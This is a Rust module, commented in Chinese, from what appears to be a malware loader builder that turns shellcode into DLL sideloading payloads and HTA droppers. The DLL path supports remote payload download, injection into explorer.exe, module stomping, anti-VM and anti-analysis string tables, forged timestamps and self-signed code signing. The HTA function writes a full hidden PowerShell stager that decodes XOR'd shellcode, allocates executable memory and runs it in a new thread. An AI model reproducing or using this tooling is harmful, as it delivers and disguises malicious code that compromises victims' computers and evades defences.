//! 非 EXE 输出形态：DLL（侧载/rundll32）与 HTA（脚本投递）。
//!
//! 复用现有编码器/资源/签名/时间戳管线，避免为每种形态各写一套
//! payload 加密逻辑 —— 形态只决定「外壳怎么编译/怎么落地」。

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use crate::builder::encode::{
    b64_encode, chacha20_xor, gen_local_src_ex, gen_payload_src_ex, gen_remote_src_ex,
};
use crate::builder::generate::load_payload;
use crate::builder::hash::{sha256, sha256_hex, wrap_payload};
use crate::builder::pe::{clear_checksum, fmt_ts, patch_timestamp, set_file_time};
use crate::builder::resource::{build_res_obj, resolve_subject};
use crate::builder::rng::{rand_byte, rand_u64};
use crate::builder::sign::{ensure_cert, sign_exe};
use crate::builder::temp::TempWorkspace;
use crate::builder::tools::{compiler, strip};
use crate::builder::{chacha_meta, validate, validate_output_file_name, GenOpts, GenResult, LOADER_SRC};

pub fn emit(opts: &GenOpts) -> Option<GenResult> {
    match opts.emit.as_str() {
        "dll" => Some(emit_dll(opts)),
        "hta" => Some(emit_hta(opts)),
        _ => None,
    }
}

fn fail(msg: String) -> GenResult {
    GenResult {
        ok: false,
        error: Some(crate::builder::error::AppError::new(
            crate::builder::error::ErrorKind::Internal,
            msg.clone(),
        )),
        log: format!("[ERROR] {msg}"),
        ..Default::default()
    }
}

/// 与 generate.rs 保持一致的编码/密钥规划。
///
/// 历史遗留：`encoding=raw` 且未显式给 key 时这里曾返回**随机** key，
/// 而 EXE 链路返回 0（= 明文）—— 同一份 payload、同一套参数，exe 与 dll
/// 的 key 语义不同，日志里的 `key=0x..` 也没法横向比对。已统一为 0（明文），
/// 要加密请显式给 key 或用 chacha20。
fn plan(opts: &GenOpts) -> (String, u8) {
    let enc = match opts.encoding.as_str() {
        "auto" => ["chunk", "chunk_r"][(rand_u64() % 2) as usize].to_string(),
        other => other.to_string(),
    };
    let key = if opts.cipher == "chacha20" || enc == "chunk" || enc == "chunk_r" || enc == "raw" {
        0
    } else {
        opts.xor_key
            .map(|k| (k & 0xFF) as u8)
            .unwrap_or_else(rand_byte)
    };
    (enc, key)
}


fn emit_dll(opts: &GenOpts) -> GenResult {
    let mut log = String::new();
    if let Err(e) = validate(opts) {
        return fail(e);
    }
    let data = match load_payload(opts) {
        Ok(d) => d,
        Err(e) => return fail(e),
    };
    let payload_sha256 = sha256_hex(&data);
    log.push_str(&format!(
        "[1] payload {} bytes · sha256 {}\n",
        data.len(),
        &payload_sha256[..16]
    ));

    let (enc, key) = plan(opts);
    if opts.harden.iter().any(|h| h == "stomp") && opts.protect != "rx" {
        return fail("stomp 与 protect=rwx/auto 互斥：请改回 RX 或关闭 stomp".into());
    }
    let (k32, nonce) = chacha_meta();
    // HMAC key：与 generate.rs 主链路同源派生（chacha key 或随机种子的 SHA-256）。
    // DLL 加载外置/远程载荷时也需要完整性校验。
    let hmac_seed: [u8; 32] = if opts.cipher == "chacha20" {
        k32
    } else {
        std::array::from_fn(|_| rand_byte())
    };
    let hmac_key: [u8; 32] = sha256(&hmac_seed);
    let stomp = if opts.harden.iter().any(|h| h == "stomp") {
        Some(if opts.stomp_dll.trim().is_empty() {
            "winhttp.dll"
        } else {
            opts.stomp_dll.trim()
        })
    } else {
        None
    };
    let remote = opts.load_mode == "remote";
    let local = opts.load_mode == "local";
    if remote && opts.remote_url.trim().is_empty() {
        return fail("远程模式必须填写 URL".into());
    }
    if local && opts.local_path.trim().is_empty() {
        return fail("分离加载(local)模式必须填写外置载荷路径".into());
    }
    // 修复：旧实现无视 load_mode，DLL 永远内嵌载荷。用户选了 remote/local，
    // 拿到的却是把 shellcode 塞进 .rdata 的 DLL，而且日志里一个字都不提。
    // 现在三种形态与 EXE 链路对齐。
    let (mut src, define): (String, String) = if remote {
        let s = if opts.obfuscate {
            crate::builder::encode::gen_remote_src_obf(
                opts.remote_url.trim(),
                key,
                stomp,
                &opts.cipher,
                &k32,
                &nonce,
            )
        } else {
            gen_remote_src_ex(
                opts.remote_url.trim(),
                key,
                stomp,
                &opts.cipher,
                &k32,
                &nonce,
            )
        };
        (s, "USE_REMOTE".to_string())
    } else if local {
        // gen_local_src_ex 自带 g_hmac_key 声明
        gen_local_src_ex(
            opts.local_path.trim(),
            &opts.cipher,
            &k32,
            &nonce,
            &hmac_key,
            stomp,
        )
    } else {
        gen_payload_src_ex(&data, key, &enc, stomp, &opts.cipher, &k32, &nonce)
    };
    if opts.payload_hmac && !local {
        src.push_str(&format!(
            "extern \"C\" const unsigned char g_hmac_key[32] = {{ {} }};\n",
            hmac_key.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(",")
        ));
    }
    // 临时工作区用 RAII：旧实现是裸 temp_dir + 只在成功路径 remove_dir_all，
    // 十余条失败早退都会在 $TMPDIR 留下含编码载荷与密钥的 embed.cpp
    // （安全审查 S-7）。
    let workspace = match TempWorkspace::new("dll") {
        Ok(w) => w,
        Err(e) => return fail(e),
    };
    let tmp = workspace.path().to_path_buf();

    let mut out_name = opts.out_name.trim().to_string();
    if out_name.is_empty() {
        out_name = "loader.dll".into();
    }
    if out_name.to_lowercase().ends_with(".exe") {
        out_name.truncate(out_name.len() - 4);
        out_name.push_str(".dll");
    } else if !out_name.to_lowercase().ends_with(".dll") {
        out_name.push_str(".dll");
    }
    if let Err(e) = validate_output_file_name(&out_name) {
        return fail(e);
    }
    let out_dir = PathBuf::from(if opts.out_dir.trim().is_empty() {
        "."
    } else {
        opts.out_dir.trim()
    });
    if let Err(e) = fs::create_dir_all(&out_dir) {
        return fail(format!("创建输出目录失败: {e}"));
    }
    let out = out_dir.join(&out_name);

    // 远程 / 分离加载时的外置载荷（与 generate.rs 的封装规则一致：
    // [4B "MLP1"][8B 长度 LE][32B HMAC][密文]）。
    let mut payload_file = String::new();
    if remote || local {
        let stem = Path::new(&out_name)
            .file_stem()
            .map(|s| s.to_string_lossy().to_string())
            .unwrap_or_else(|| "loader".into());
        let pl = if local {
            let base = Path::new(opts.local_path.trim())
                .file_name()
                .map(|s| s.to_string_lossy().to_string())
                .unwrap_or_else(|| format!("{stem}.payload"));
            out_dir.join(base)
        } else {
            out_dir.join(format!("{stem}.payload"))
        };
        let enc_bytes: Vec<u8> = if opts.cipher == "chacha20" {
            chacha20_xor(&data, &k32, &nonce)
        } else if key != 0 {
            data.iter().map(|b| b ^ key).collect()
        } else {
            data.clone()
        };
        let wire = if opts.payload_hmac || local {
            wrap_payload(&enc_bytes, &hmac_key)
        } else {
            enc_bytes.clone()
        };
        if let Err(e) = fs::write(&pl, &wire) {
            return fail(format!("写入外置载荷失败: {e}"));
        }
        payload_file = pl.to_string_lossy().to_string();
        log.push_str(&format!(
            "[1b] {}载荷: {} ({} bytes)\n",
            if remote { "待上传" } else { "外置" },
            pl.display(),
            wire.len()
        ));
    }

    let cc = match compiler(&opts.arch) {
        Some(c) => c,
        None => return fail("未找到 mingw-w64 g++".into()),
    };
    let loader = tmp.join("loader.cpp");
    let embed = tmp.join("embed.cpp");
    let strob = tmp.join("strob.cpp");
    // 与 EXE 链路共用同一套生成期改写（G1 去明文 + G4 多态），
    // 否则 DLL 会成为"字符串全明文"的那条漏网路径。
    let loader_body = if opts.obfuscate {
        crate::builder::stealth::polymorph(&crate::builder::stealth::harden_strings(LOADER_SRC))
    } else {
        LOADER_SRC.to_string()
    };
    if fs::write(&loader, &loader_body).is_err() || fs::write(&embed, &src).is_err() {
        return fail("写入临时源码失败".into());
    }
    if opts.obfuscate {
        let tbl = crate::builder::stealth::gen_strob(
            &crate::builder::generate::TOOL_BLACKLIST,
            &crate::builder::generate::WINDOW_BLACKLIST,
            &crate::builder::generate::VM_TRACE_LIST,
            &crate::builder::generate::USER_TRACE_LIST,
        );
        if let Err(e) = fs::write(&strob, tbl) {
            return fail(format!("写入混淆字符串表失败: {e}"));
        }
    }

    let mut args: Vec<String> = vec![
        loader.to_string_lossy().into(),
        embed.to_string_lossy().into(),
        format!("-D{define}"),
        "-DLOADER_DLL".into(),
        "-o".into(),
        out.to_string_lossy().into(),
        "-shared".into(),
    ];
    for f in ["-O2", "-w", "-s", "-static", "-static-libgcc", "-static-libstdc++"] {
        args.push(f.into());
    }
    if opts.show_errors {
        args.push("-DSHOW_ERRORS".into());
    }
    // 统一 loader.cpp 编译宏（与 generate.rs 共用同一事实源，防止漂移）。
    args.extend(crate::builder::collect_loader_macros(opts));
    // 外置载荷（local）分支在 loader.cpp 里按 PAYLOAD_HMAC 编译，必须匹配
    // generate.rs 的强制行为 —— 否则 DLL 版会读到没有头的裸密文。
    if local && !opts.payload_hmac {
        args.push("-DPAYLOAD_HMAC".into());
    }
    if remote && opts.beacon_delay_ms > 0 {
        let cfg = tmp.join("beacon_cfg.cpp");
        if fs::write(
            &cfg,
            format!(
                "extern \"C\" const unsigned int g_beacon_delay_ms = {}u;\n",
                opts.beacon_delay_ms
            ),
        )
        .is_err()
        {
            return fail("写入 beacon 配置失败".into());
        }
        args.push("-DBEACON_DELAY".into());
        args.push(cfg.to_string_lossy().into());
    }
    if opts.obfuscate {
        args.push(strob.to_string_lossy().into());
    }
    if !opts.guard_file.trim().is_empty() {
        let cfg = tmp.join("guard_cfg.cpp");
        if fs::write(
            &cfg,
            crate::builder::encode::gen_guard_src(opts.guard_file.trim(), &opts.guard_mode),
        )
        .is_err()
        {
            return fail("写入守卫配置失败".into());
        }
        args.push(cfg.to_string_lossy().into());
        args.push("-DGUARD_FILE".into());
    }

    if opts.inject != "none" && !opts.inject.is_empty() {
        let cfg = tmp.join("inject_cfg.cpp");
        let target = if opts.inject_target.trim().is_empty() {
            "explorer.exe"
        } else {
            opts.inject_target.trim()
        };
        let _ = fs::write(
            &cfg,
            format!(
                "extern \"C\" const char *g_inject_target = \"{}\";\n",
                // 统一用 C 转义：旧实现只替换 \ 和 "，遇到换行/制表符会编译失败
                crate::builder::encode::c_escape(target)
            ),
        );
        args.push(cfg.to_string_lossy().into());
    }

    let mut icon_obj: Option<PathBuf> = None;
    if !opts.icon.trim().is_empty() || !opts.decoy.trim().is_empty() {
        match build_res_obj(
            if opts.icon.trim().is_empty() {
                None
            } else {
                Some(opts.icon.trim())
            },
            &tmp,
            &opts.arch,
            opts.res_full,
            if opts.decoy.trim().is_empty() {
                None
            } else {
                Some(opts.decoy.trim())
            },
        ) {
            Ok(o) => icon_obj = Some(o),
            Err(e) => return fail(format!("资源处理失败: {e}")),
        }
    }
    if let Some(o) = &icon_obj {
        args.push(o.to_string_lossy().into());
    }

    log.push_str(&format!("[2] {cc} {}\n", args.join(" ")));
    match Command::new(&cc).args(&args).output() {
        Ok(r) if r.status.success() => {}
        Ok(r) => return fail(format!("编译失败:\n{}", String::from_utf8_lossy(&r.stderr))),
        Err(e) => return fail(format!("调用编译器失败: {e}")),
    }

    if let Some(st) = strip(&opts.arch) {
        let _ = Command::new(st).args(["--strip-all"]).arg(&out).output();
    }

    let mut time_ts = 0u32;
    if opts.time_mode == "random" {
        let now = if crate::builder::rng::seeded() {
            1_760_000_000i64
        } else {
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_secs() as i64)
                .unwrap_or(0)
        };
        time_ts = (now - 30 * 86400 - (rand_u64() % (730 * 86400)) as i64).max(0) as u32;
    } else if opts.time_mode == "custom" {
        if let Some(ts) = crate::builder::pe::parse_datetime(&opts.time_value) {
            time_ts = ts.max(0) as u32;
        }
    }
    if time_ts != 0 {
        if let Ok(n) = patch_timestamp(&out, time_ts) {
            log.push_str(&format!("[3] 时间戳 -> {} ({n} 处)\n", fmt_ts(time_ts as i64)));
        }
    }
    let _ = clear_checksum(&out);

    if opts.sign {
        let subject = resolve_subject(opts);
        match ensure_cert(&subject) {
            Ok((pfx, pass)) => match sign_exe(
                &out,
                &pfx,
                &pass,
                Path::new(&out_name)
                    .file_stem()
                    .map(|s| s.to_string_lossy().to_string())
                    .unwrap_or_else(|| "Application".into())
                    .as_str(),
                &opts.tsa_url,
            ) {
                Ok(_) => log.push_str("[4] 已签名\n"),
                Err(e) => log.push_str(&format!("[4] 签名失败(已跳过): {e}\n")),
            },
            Err(e) => log.push_str(&format!("[4] 证书失败(已跳过): {e}\n")),
        }
    }
    if time_ts != 0 {
        let _ = set_file_time(&out, time_ts as i64);
    }

    let size = fs::metadata(&out).map(|m| m.len()).unwrap_or(0);
    let sha256 = fs::read(&out).map(|b| sha256_hex(&b)).unwrap_or_default();
    log.push_str(&format!("[5] OK -> {} ({} bytes)\n", out.display(), size));
    if workspace.kept() {
        log.push_str(&format!("[keep] 中间源码: {}\n", tmp.display()));
        // 交出所有权，避免 Drop 清理掉
        let _ = workspace.into_path();
    }
    GenResult {
        ok: true,
        log,
        output: out.to_string_lossy().to_string(),
        size,
        uuid_count: 0,
        key,
        payload_file,
        time_ts,
        sha256,
        payload_sha256,
        ..Default::default()
    }
}

fn emit_hta(opts: &GenOpts) -> GenResult {
    let mut log = String::new();
    if let Err(e) = validate(opts) {
        return fail(e);
    }
    // HTA 是「PowerShell 反射加载」外壳：loader.cpp 完全不参与，因此所有
    // 发生在 loader 侧的加固/注入/加密/门禁都没有落点。旧实现静默丢弃这些
    // 选项（用户勾了 amsi 却得到一份没有任何规避的 HTA）。现在逐项列出来。
    let mut dropped: Vec<String> = Vec::new();
    if opts.cipher == "chacha20" {
        dropped.push("cipher=chacha20（HTA 只用 XOR）".into());
    }
    if !opts.harden.is_empty() {
        dropped.push(format!("harden={}", opts.harden.join("+")));
    }
    if !opts.inject.is_empty() && opts.inject != "none" {
        dropped.push(format!("inject={}", opts.inject));
    }
    if !opts.load_mode.is_empty() && opts.load_mode != "embed" {
        dropped.push(format!("load_mode={}", opts.load_mode));
    }
    if opts.sign {
        dropped.push("sign（HTA 不签名）".into());
    }
    if opts.time_mode != "none" {
        dropped.push(format!("time={}", opts.time_mode));
    }
    if !opts.guard_file.trim().is_empty() {
        dropped.push(format!("guard={}", opts.guard_file.trim()));
    }
    if !opts.harden.is_empty() && opts.arch != "x64" {
        dropped.push(format!("arch={}（HTA 与架构无关）", opts.arch));
    }
    if !dropped.is_empty() {
        log.push_str(&format!(
            "[!] HTA 形态不适用，以下选项已忽略: {}\n",
            dropped.join(" · ")
        ));
    }
    let data = match load_payload(opts) {
        Ok(d) => d,
        Err(e) => return fail(e),
    };
    let key = opts
        .xor_key
        .map(|k| (k & 0xFF) as u8)
        .unwrap_or_else(rand_byte);
    let enc: Vec<u8> = data.iter().map(|b| b ^ key).collect();
    let b64 = b64_encode(&enc);

    let ps = format!(
        "Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;\
public class ML{{[DllImport(\"kernel32\")]public static extern IntPtr VirtualAlloc(IntPtr a,uint s,uint t,uint p);\
[DllImport(\"kernel32\")]public static extern IntPtr CreateThread(IntPtr a,uint b,IntPtr c,IntPtr d,uint e,IntPtr f);\
[DllImport(\"kernel32\")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);}}';\
$d=[Convert]::FromBase64String('{b64}');\
for($i=0;$i -lt $d.Length;$i++){{$d[$i]=$d[$i] -bxor 0x{key:02X}}};\
$m=[ML]::VirtualAlloc([IntPtr]::Zero,$d.Length,0x3000,0x40);\
[Runtime.InteropServices.Marshal]::Copy($d,0,$m,$d.Length);\
$t=[ML]::CreateThread([IntPtr]::Zero,0,$m,[IntPtr]::Zero,0,[IntPtr]::Zero);\
[ML]::WaitForSingleObject($t,0xFFFFFFFF);"
    );
    let ps_wide: Vec<u8> = ps.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    let ps_b64 = b64_encode(&ps_wide);

    let html = format!(
        r##"<html><head><meta charset="utf-8"><title>Document</title>
<hta:application id="app" showintaskbar="no" scroll="no" singleinstance="yes"/>
</head><body bgcolor="#f4f4f4">
<script language="javascript">
var sh = new ActiveXObject("WScript.Shell");
sh.Run("powershell -nop -w hidden -enc {ps_b64}", 0, false);
window.close();
</script>
</body></html>
"##
    );

    let mut out_name = opts.out_name.trim().to_string();
    if out_name.is_empty() {
        out_name = "document.hta".into();
    }
    if out_name.to_lowercase().ends_with(".exe") {
        out_name.truncate(out_name.len() - 4);
        out_name.push_str(".hta");
    } else if !out_name.to_lowercase().ends_with(".hta") {
        out_name.push_str(".hta");
    }
    if let Err(e) = validate_output_file_name(&out_name) {
        return fail(e);
    }
    let out_dir = PathBuf::from(if opts.out_dir.trim().is_empty() {
        "."
    } else {
        opts.out_dir.trim()
    });
    let _ = fs::create_dir_all(&out_dir);
    let out = out_dir.join(&out_name);
    if let Err(e) = fs::write(&out, &html) {
        return fail(format!("写入失败: {e}"));
    }
    let size = html.len() as u64;
    let sha256 = sha256_hex(html.as_bytes());
    log.push_str(&format!(
        "[1] HTA 生成完成: payload {} bytes, xor 0x{key:02X}\n[2] OK -> {} ({} bytes)",
        data.len(),
        out.display(),
        size
    ));
    GenResult {
        ok: true,
        log,
        output: out.to_string_lossy().to_string(),
        size,
        uuid_count: 0,
        key,
        payload_file: String::new(),
        time_ts: 0,
        sha256,
        payload_sha256: sha256_hex(&data),
        ..Default::default()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::builder::GenOpts;

    fn base() -> GenOpts {
        let mut o = GenOpts::default();
        o.emit = "hta".into();
        o.out_dir = std::env::temp_dir().to_string_lossy().to_string();
        o.out_name = "t.hta".into();
        o.payload = std::env::temp_dir()
            .join("ml_hta_payload.bin")
            .to_string_lossy()
            .to_string();
        std::fs::write(&o.payload, b"ABCDEFGH").unwrap();
        o
    }

    #[test]
    fn hta_contains_powershell_stub() {
        let r = emit_hta(&base());
        assert!(r.ok, "{}", r.log);
        let s = std::fs::read_to_string(&r.output).unwrap();
        assert!(s.contains("powershell"));
        assert!(s.contains("ActiveXObject"));
        assert!(s.contains("-enc"));
    }

    #[test]
    fn exe_emit_is_none() {
        let mut o = base();
        o.emit = "exe".into();
        assert!(emit(&o).is_none());
    }
}
